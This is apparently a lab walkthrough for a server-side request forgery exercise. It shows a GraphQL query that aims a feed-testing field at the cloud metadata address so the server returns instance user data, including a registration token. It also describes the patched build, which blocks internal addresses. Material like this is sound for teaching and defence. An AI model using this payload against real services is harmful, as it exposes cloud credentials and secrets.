# GQL-02 · An argument three levels down

**Account:** `maya.chen` (API key from **Settings → API keys**) · **Endpoint:** `POST /graphql` · **Docs:**
`/developers/graphql`

## 1. Find the field

Introspection is on. `Workspace` has `feedSource(id: ID!): FeedSource`, and `FeedSource` has
`test(url: String): FeedSourceTest!` with `status` and `body`: it fetches an address the way the source would.

```graphql
query { workspace { feedSource(id: "1") { title test { status body } } } }
```

returns the Northwind feed's status and the start of its body.

## 2. Ask it for the metadata service

```graphql
query { workspace { feedSource(id: "1") { test(url: "http://169.254.169.254/latest/user-data") { status body } } } }
```

The feeds service fetches the address as given. The instance's user data comes back in `body`, with
`registration_token = <token>`. The dashboard marks the lab solved.

## 3. What the patched build does

The patched build sends the fetch through `safe_fetch`, which refuses link-local, loopback and private addresses. The
query returns the error *We couldn't fetch that URL.*, and the dashboard shows the attempt as blocked. Testing public
addresses works as before.
